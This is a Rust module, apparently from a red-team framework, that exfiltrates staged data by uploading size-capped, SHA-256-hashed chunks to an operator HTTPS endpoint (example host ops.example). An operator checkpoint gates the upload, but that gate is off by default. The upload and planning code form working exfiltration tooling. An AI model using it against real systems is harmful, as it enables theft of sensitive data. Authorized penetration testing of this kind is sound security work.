//! Exfiltration (ATT&CK TA0010) — staged, size-capped, hash-verified, gated.
//!
//! Authorized red-team exfiltration is about *proving* data access, not moving
//! everything. This module chunks a staged file, uploads it to an
//! operator-controlled HTTPS endpoint (with an optional bearer token), records
//! the overall SHA-256, enforces a byte cap, and **requires the operator
//! checkpoint to allow `exfil`** under `--checkpoints enforce`.
//!
//! No DNS tunnelling or covert channels are shipped here on purpose; the goal is
//! a defensible, auditable proof with a receipt, not a stealth bulk extractor.

use serde::Serialize;
use sha2::{Digest, Sha256};

#[derive(Debug, Clone, Serialize)]
pub struct ExfilReport {
    pub endpoint: String,
    pub name: String,
    pub bytes: usize,
    pub chunks: usize,
    pub sha256: String,
}

fn sha256_hex(bytes: &[u8]) -> String {
    let d = Sha256::digest(bytes);
    d.iter().map(|b| format!("{b:02x}")).collect()
}

/// Split `data` into `size`-byte chunks (pure; unit-tested).
pub fn chunk<'a>(data: &'a [u8], size: usize) -> Vec<&'a [u8]> {
    let s = size.max(1);
    data.chunks(s).collect()
}

/// Pure gate decision for exfiltration under a checkpoint mode.
pub fn check_gate(mode: crate::checkpoint::Enforcement, allowed: bool) -> Result<(), String> {
    use crate::checkpoint::GateDecision;
    let v = crate::checkpoint::Verdict {
        high_impact: true,
        id: "exfil",
        reason: "data exfiltration",
    };
    match crate::checkpoint::decide(mode, &v, allowed) {
        GateDecision::Block(_) => Err(
            "exfiltration is blocked by the operator checkpoint — run with --checkpoints record, or allow `exfil` (NEUROSPLOIT_CHECKPOINT_ALLOW=exfil)"
                .into(),
        ),
        _ => Ok(()),
    }
}

/// Gate using the current environment (off by default).
pub fn gate() -> Result<(), String> {
    check_gate(
        crate::checkpoint::Enforcement::from_env(),
        crate::checkpoint::allowlisted("exfil"),
    )
}

/// Plan: summarize a run's staged collection and suggest an exfil channel.
pub fn plan(workdir: Option<&str>) -> serde_json::Value {
    let items = crate::collect::load(workdir);
    let total: u64 = items.iter().map(|i| i.bytes).sum();
    let high = items.iter().filter(|i| i.sensitivity == "high").count();
    serde_json::json!({
        "items": items.len(),
        "total_bytes": total,
        "high_sensitivity": high,
        "gated": gate().is_ok(),
        "checkpoint_mode": format!("{:?}", crate::checkpoint::Enforcement::from_env()),
        "suggested": "https upload (small proof set), size-capped; keep high-sensitivity items minimal",
        "items_detail": items,
    })
}

/// Upload a file to an operator endpoint in chunks, with a byte cap and hash.
pub async fn upload_https(
    endpoint: &str,
    token: &str,
    name: &str,
    data: &[u8],
    chunk_size: usize,
    max_bytes: usize,
    timeout_secs: u64,
) -> Result<ExfilReport, String> {
    gate()?;
    if endpoint.trim().is_empty() {
        return Err("an exfiltration endpoint is required (e.g. https://ops.example/upload)".into());
    }
    if data.len() > max_bytes {
        return Err(format!(
            "refusing to exfiltrate {} bytes (cap {max_bytes}); pick a smaller proof set or raise --max-bytes",
            data.len()
        ));
    }
    let parts = chunk(data, chunk_size);
    let total = parts.len();
    let client = reqwest::Client::new();
    for (i, part) in parts.iter().enumerate() {
        let mut req = client
            .post(endpoint)
            .header("content-type", "application/octet-stream")
            .header("x-neurosploit-name", name)
            .header("x-neurosploit-chunk", format!("{}/{}", i + 1, total))
            .header("x-neurosploit-sha256", sha256_hex(part))
            .timeout(std::time::Duration::from_secs(timeout_secs.max(1)))
            .body(part.to_vec());
        if !token.is_empty() {
            req = req.header("authorization", format!("Bearer {token}"));
        }
        let resp = req.send().await.map_err(|e| format!("upload chunk {} failed: {e}", i + 1))?;
        if !resp.status().is_success() {
            return Err(format!("upload chunk {} returned HTTP {}", i + 1, resp.status()));
        }
    }
    let report = ExfilReport {
        endpoint: endpoint.to_string(),
        name: name.to_string(),
        bytes: data.len(),
        chunks: total,
        sha256: sha256_hex(data),
    };
    crate::activity::record_step(
        "exfil",
        &format!("{} ({} bytes → {})", name, data.len(), endpoint),
        &format!("sha256={}", report.sha256),
        0,
        true,
    );
    Ok(report)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn chunking_covers_all_bytes() {
        let data = vec![7u8; 10];
        let parts = chunk(&data, 4);
        assert_eq!(parts.len(), 3);
        assert_eq!(parts.iter().map(|p| p.len()).sum::<usize>(), 10);
        assert_eq!(parts[0].len(), 4);
        assert_eq!(parts[2].len(), 2);
    }

    #[test]
    fn enforce_blocks_exfil_unless_allowed() {
        use crate::checkpoint::Enforcement;
        assert!(check_gate(Enforcement::Off, false).is_ok());
        assert!(check_gate(Enforcement::Record, false).is_ok());
        assert!(check_gate(Enforcement::Enforce, false).is_err());
        assert!(check_gate(Enforcement::Enforce, true).is_ok());
    }
}
